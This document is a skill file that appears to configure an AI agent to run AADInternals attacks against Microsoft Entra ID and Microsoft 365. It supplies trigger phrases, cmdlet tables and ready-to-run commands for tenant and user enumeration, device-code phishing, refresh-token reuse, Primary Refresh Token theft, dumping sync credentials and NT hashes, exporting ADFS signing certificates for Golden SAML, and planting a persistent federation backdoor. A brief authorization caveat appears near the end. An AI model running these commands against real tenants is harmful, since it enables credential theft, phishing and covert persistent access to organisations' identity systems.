---
name: aadinternals
description: Use this skill whenever a task involves Azure AD / Entra ID / Microsoft 365 attacks, cloud identity recon, tenant enumeration, federation and ADFS abuse, Golden SAML, Primary Refresh Token (PRT) theft, FOCI refresh-token reuse, device-code phishing, Azure AD Connect sync-credential extraction, hybrid identity attacks, or any use of AADInternals. Trigger on phrases like "enumerate the tenant", "find the tenant ID", "is this domain federated", "recon Azure AD", "steal the PRT", "forge a SAML token", "dump sync credentials", "abuse the refresh token", "phish a device code", "backdoor the federation", or any mention of AADInternals / aadinternals directly — even if the user doesn't name the module explicitly but the task is Entra ID / M365 offensive identity work.
---

# AADInternals

## What It Is

AADInternals is a PowerShell module for offensive security against Microsoft Entra ID (Azure AD) and Microsoft 365. It covers the full kill chain: unauthenticated tenant recon, token acquisition and abuse, user enumeration, hybrid-identity attacks (Azure AD Connect), PRT/device theft, Golden SAML, and federation backdoors.

**Check installed:** `pwsh -c "Import-Module AADInternals; (Get-Module AADInternals).Version"` (or `Get-Module -ListAvailable AADInternals`)
**This is a PowerShell module, not a binary** — it runs on Windows PowerShell 5.1+ or `pwsh`. Install with `Install-Module AADInternals -Force`. No local root/admin needed for most recon; hybrid-identity and PRT cmdlets must run on the relevant host (e.g. the Azure AD Connect server as admin, or a joined Windows device). Many cmdlets need a valid access token cached first.

---

## How It Works

1. **Unauthenticated recon** — queries public Microsoft endpoints (`login.microsoftonline.com`, `autodiscover`, `getuserrealm`) to resolve tenant ID, registered domains, federation type, and validate usernames. No credentials required.
2. **Token acquisition** — obtains OAuth access/refresh tokens interactively, via device-code flow, or by reusing a stolen refresh token (FOCI family). Tokens cache to disk with `-SaveToCache`.
3. **Authenticated recon** — with a cached AAD Graph or MS Graph token, enumerates users, groups, admins, service principals, and Conditional Access policies as a guest or insider.
4. **Hybrid identity** — on an Azure AD Connect server, extracts sync credentials; performs Azure AD "DCSync" to pull NT hashes via directory replication.
5. **PRT / device** — extracts the Primary Refresh Token and device certificates/transport keys from a joined Windows device for SSO impersonation.
6. **Federation abuse** — exports ADFS token-signing certificates (Golden SAML) and converts a managed domain to federated with an attacker IDP (backdoor).

**Default behavior:** there is no default — you call specific cmdlets. The session is **not persistent in this harness**: the executor launches a fresh `pwsh` each call, so **every** command must be prefixed with `Import-Module AADInternals;`.

---

## Agent Integration — Hannibal

- **Invoke:** PowerShell — `pwsh -c "Import-Module AADInternals; <Cmdlet> [params]"`. Always prefix with `Import-Module AADInternals;` because each call is a fresh session.
- **Privileges:** no local admin for unauthenticated recon and token cmdlets. `Get-AADIntSyncCredentials` must run on the AADConnect server (as admin); PRT/device cmdlets run on a joined Windows device; `ConvertTo-AADIntBackdoor` requires a Global Admin token.
- **Token cache:** run a token cmdlet with `-SaveToCache` first; subsequent cmdlets read the cache. **AAD Graph and MS Graph are different tokens** — match the token type to the cmdlet (see Token Reference).
- **Timeouts:** unauthenticated recon ~5–30s; interactive/device-code token flows block on human auth — set a generous timeout or expect a code prompt; insider recon over a large tenant 1–10 min.
- **Exit codes:** PowerShell errors throw — capture `$?`/try-catch. A thrown exception (expired token, missing module, wrong token type) is a failure, not "nothing found".
- **Nothing-found vs failure:** an empty result set (e.g. `Get-AADIntUsers` returns nothing) with no exception = legitimately empty. "Access token not found from cache" or "401" = token/privilege failure — re-acquire the right token.
- **Cleanup:** delete cached tokens (`Clear-AADIntCache` if available, or remove the cache file) and any exported certs/keys when done. `ConvertTo-AADIntBackdoor` leaves a persistent federation change — revert it.
- **Chain output to:** ROADtools/AzureHound (graph), roadrecon, Mimikatz (PRT → cookie), Impacket (NT hashes from `Get-AADIntUserNTHash`), or feed enumerated UPNs into password-spray tooling.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Full unauthenticated tenant recon | `Invoke-AADIntReconAsOutsider -DomainName <domain>` |
| Just the tenant ID | `Get-AADIntTenantID -Domain <domain>` |
| All registered domains | `Get-AADIntTenantDomains -Domain <domain>` |
| Is the domain federated / ADFS? | `Get-AADIntLoginInformation -Domain <domain>` |
| Validate which users exist | `Invoke-AADIntUserEnumerationAsOutsider -UserEmails <a@d>,<b@d>` |
| Get an MS Graph token | `Get-AADIntAccessTokenForMSGraph -SaveToCache` |
| Get an AAD Graph token | `Get-AADIntAccessTokenForAADGraph -SaveToCache` |
| Device-code phish | `Get-AADIntAccessTokenForMSGraph -DeviceCode -SaveToCache` |
| Reuse a stolen refresh token | `Get-AADIntAccessTokenWithRefreshToken -ClientId <id> -Resource <res> -TenantId <tid> -RefreshToken <rt>` |
| Decode a JWT | `Read-AADIntAccessToken -AccessToken $at` |
| Enumerate as guest | `Invoke-AADIntReconAsGuest` (AAD Graph token) |
| Full insider recon | `Invoke-AADIntReconAsInsider` (AAD Graph token) |
| List all users | `Get-AADIntUsers` (AAD Graph token) |
| List Global Admins | `Get-AADIntGlobalAdmins` (AAD Graph token) |
| List Conditional Access | `Get-AADIntConditionalAccessPolicies` (MS Graph token) |
| Steal PRT from device | `Get-AADIntUserPRTToken` |
| Dump AADConnect sync creds | `Get-AADIntSyncCredentials` (on AADConnect server) |
| Azure AD DCSync (NT hash) | `Get-AADIntUserNTHash -ObjectId <id>` (AAD Graph token) |
| Golden SAML prereq | `Export-AADIntADFSCertificates` |
| Federation backdoor | `ConvertTo-AADIntBackdoor -DomainName <domain>` (Global Admin) |

---

## Token Type Reference

Match the token to the cmdlet or it throws. Acquire and cache the right one first.

| Token cmdlet | Cmdlets that need it |
|--------------|----------------------|
| `Get-AADIntAccessTokenForAADGraph -SaveToCache` | `Get-AADIntUsers`, `Get-AADIntUser`, `Get-AADIntGlobalAdmins`, `Get-AADIntServicePrincipals`, `Invoke-AADIntReconAsInsider`, `Invoke-AADIntReconAsGuest`, `Get-AADIntUserNTHash`, `ConvertTo-AADIntBackdoor` |
| `Get-AADIntAccessTokenForMSGraph -SaveToCache` | `Get-AADIntConditionalAccessPolicies`, `Get-AADIntAzureADFeatures` |
| `Get-AADIntAccessTokenForEXO -SaveToCache` | Exchange Online operations |
| `Get-AADIntAccessTokenForAzureCoreManagemnt -SaveToCache` | Azure resource management (note the module's typo in the name) |
| None — unauthenticated | `Get-AADIntTenantID`, `Get-AADIntTenantDomains`, `Get-AADIntLoginInformation`, `Invoke-AADIntReconAsOutsider`, `Invoke-AADIntUserEnumerationAsOutsider` |

---

## Cmdlet Reference

### Unauthenticated recon (no creds)
| Cmdlet | Purpose |
|--------|---------|
| `Invoke-AADIntReconAsOutsider -DomainName <d>` | Tenant ID, domains, federation type, MX, SPF, DMARC |
| `Get-AADIntTenantID -Domain <d>` | Tenant GUID |
| `Get-AADIntTenantDomains -Domain <d>` | All verified domains in the tenant |
| `Get-AADIntLoginInformation -Domain <d>` | Realm / federation (Managed vs Federated, ADFS URL) |
| `Invoke-AADIntUserEnumerationAsOutsider -UserEmails <array>` | Valid-user check — **param is `-UserEmails` (array), NOT `-UserName`** |

### Token acquisition
| Cmdlet | Purpose |
|--------|---------|
| `Get-AADIntAccessTokenForMSGraph -SaveToCache` | Interactive MS Graph token |
| `Get-AADIntAccessTokenForAADGraph -SaveToCache` | Interactive AAD Graph token |
| `Get-AADIntAccessTokenForMSGraph -DeviceCode -SaveToCache` | Device-code phishing flow |
| `Get-AADIntAccessTokenForMSGraph -RefreshToken $rt -SaveToCache` | New MS Graph token from a refresh token |
| `Get-AADIntAccessTokenForEXO -RefreshToken $rt -SaveToCache` | Exchange Online token from a refresh token |
| `Get-AADIntAccessTokenWithRefreshToken -ClientId <id> -Resource <res> -TenantId <tid> -RefreshToken <rt>` | FOCI reuse — **requires all four params** |
| `Read-AADIntAccessToken -AccessToken $at` | Decode a JWT and show claims |
| `Export-AADIntAzureCliTokens` | Pull cached Azure CLI tokens from disk |
| `Export-AADIntTeamsTokens` | Pull cached Teams tokens from SQLite |

### Authenticated recon
| Cmdlet | Token |
|--------|-------|
| `Invoke-AADIntReconAsGuest` | AAD Graph |
| `Invoke-AADIntReconAsInsider` | AAD Graph |
| `Get-AADIntUsers` | AAD Graph |
| `Get-AADIntGlobalAdmins` | AAD Graph |
| `Get-AADIntServicePrincipals` | AAD Graph |
| `Get-AADIntConditionalAccessPolicies` | MS Graph |

### Hybrid identity
| Cmdlet | Purpose |
|--------|---------|
| `Get-AADIntSyncCredentials` | Extract AADConnect sync account creds (run on the AADConnect server) |
| `Get-AADIntUserNTHash -ObjectId <id>` | Azure AD "DCSync" — pull NT hash via directory replication (AAD Graph) |

### PRT / device
| Cmdlet | Purpose |
|--------|---------|
| `Get-AADIntUserPRTToken` | Extract the Primary Refresh Token from the current joined device |
| `New-AADIntUserPRTToken -AccessToken $at` | Create a PRT token — **param is `-AccessToken`, NOT `-RefreshToken`/`-SessionKey`** |
| `Export-AADIntLocalDeviceCertificate` | Export the device certificate (impersonation) |
| `Export-AADIntLocalDeviceTransportKey` | Export the device transport key |
| `Export-AADIntProxyAgentCertificates` | Export PTA agent certs (Pass-Through Auth bypass) |

### Federation / Golden SAML
| Cmdlet | Purpose |
|--------|---------|
| `Export-AADIntADFSCertificates` | Export ADFS token-signing certs (Golden SAML prerequisite) |
| `ConvertTo-AADIntBackdoor -DomainName <d>` | Convert a domain to federated with an attacker IDP (persistent backdoor; Global Admin) |

---

## Key Attack Chains

| Chain | Steps |
|-------|-------|
| **PRT theft** | `Get-AADIntUserPRTToken` → use PRT for SSO to any M365 resource |
| **Sync abuse** | `Get-AADIntSyncCredentials` → reset any non-admin password via AADConnect |
| **Golden SAML** | `Export-AADIntADFSCertificates` → forge SAML tokens → federated app access |
| **Federation backdoor** | `ConvertTo-AADIntBackdoor` → persistent access surviving password resets |
| **FOCI reuse** | `Get-AADIntAccessTokenWithRefreshToken` → new token for any MS resource from one refresh token |

---

## Common Commands

```powershell
# Always import first (fresh pwsh session each call)
Import-Module AADInternals

# Unauthenticated tenant recon
Import-Module AADInternals; Invoke-AADIntReconAsOutsider -DomainName target.com | Format-Table
Import-Module AADInternals; Get-AADIntTenantID -Domain target.com
Import-Module AADInternals; Get-AADIntLoginInformation -Domain target.com   # federated or managed?

# Valid-user enumeration (param is -UserEmails, accepts an array)
Import-Module AADInternals; Invoke-AADIntUserEnumerationAsOutsider -UserEmails user@target.com,admin@target.com

# Get + cache an AAD Graph token, then enumerate
Import-Module AADInternals; Get-AADIntAccessTokenForAADGraph -SaveToCache; Get-AADIntUsers | Select-Object UserPrincipalName,DisplayName,Department
Import-Module AADInternals; Get-AADIntAccessTokenForAADGraph -SaveToCache; Get-AADIntGlobalAdmins

# Conditional Access (needs MS Graph token)
Import-Module AADInternals; Get-AADIntAccessTokenForMSGraph -SaveToCache; Get-AADIntConditionalAccessPolicies

# Device-code phishing
Import-Module AADInternals; Get-AADIntAccessTokenForMSGraph -DeviceCode -SaveToCache

# FOCI refresh-token reuse (all four params required)
Import-Module AADInternals; Get-AADIntAccessTokenWithRefreshToken -ClientId '1fec8e78-bce4-4aaf-ab1b-5451cc387264' -Resource 'https://graph.microsoft.com' -TenantId $tid -RefreshToken $rt

# Hybrid identity: dump sync creds on the AADConnect server
Import-Module AADInternals; Get-AADIntSyncCredentials

# Azure AD DCSync — pull an NT hash
Import-Module AADInternals; Get-AADIntAccessTokenForAADGraph -SaveToCache; Get-AADIntUserNTHash -ObjectId 'xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx'

# PRT theft on a joined device
Import-Module AADInternals; Get-AADIntUserPRTToken

# Golden SAML prerequisite
Import-Module AADInternals; Export-AADIntADFSCertificates

# Decode a token to inspect aud/scp/roles/upn/tid
Import-Module AADInternals; Read-AADIntAccessToken -AccessToken $at | Select-Object aud,roles,scp,upn,tid

# Discover available cmdlets (when unsure a cmdlet exists)
Import-Module AADInternals; Get-Command -Module AADInternals | Where-Object Name -like "*keyword*"
```

---

## Caveats

- **Authorization is mandatory.** These are real attacks against a live tenant. Only run against tenants you own or are explicitly authorized (in writing) to test. Many operations are logged and some are destructive.
- **Every call needs `Import-Module AADInternals;`** — the executor uses a fresh `pwsh` per command; the module does not persist.
- **Match the token type.** AAD Graph ≠ MS Graph. Acquire the correct one with `-SaveToCache` before the dependent cmdlet, or it throws.
- **Known module typo:** the Azure Core Management token cmdlet is `Get-AADIntAccessTokenForAzureCoreManagemnt` (missing the second "e"). Use the typo'd spelling — it's a bug in the module.
- **Param gotchas:** user enumeration uses `-UserEmails` (array), not `-UserName`. `New-AADIntUserPRTToken` uses `-AccessToken`, not `-RefreshToken`/`-SessionKey`.
- **`ConvertTo-AADIntBackdoor` is high-impact and persistent** — it changes domain federation and requires Global Admin. Track it and revert it after testing.
- **Loud operations:** user enumeration and password spraying appear in Entra ID sign-in logs; insider recon and federation changes appear in audit logs.
- **Context matters:** `Get-AADIntSyncCredentials` only works on the AADConnect server; PRT/device cmdlets only on a joined Windows device. They are not remote.
- If unsure a cmdlet or parameter exists on the installed version, confirm with `Get-Command -Module AADInternals` and `Get-Help <Cmdlet> -Full`.
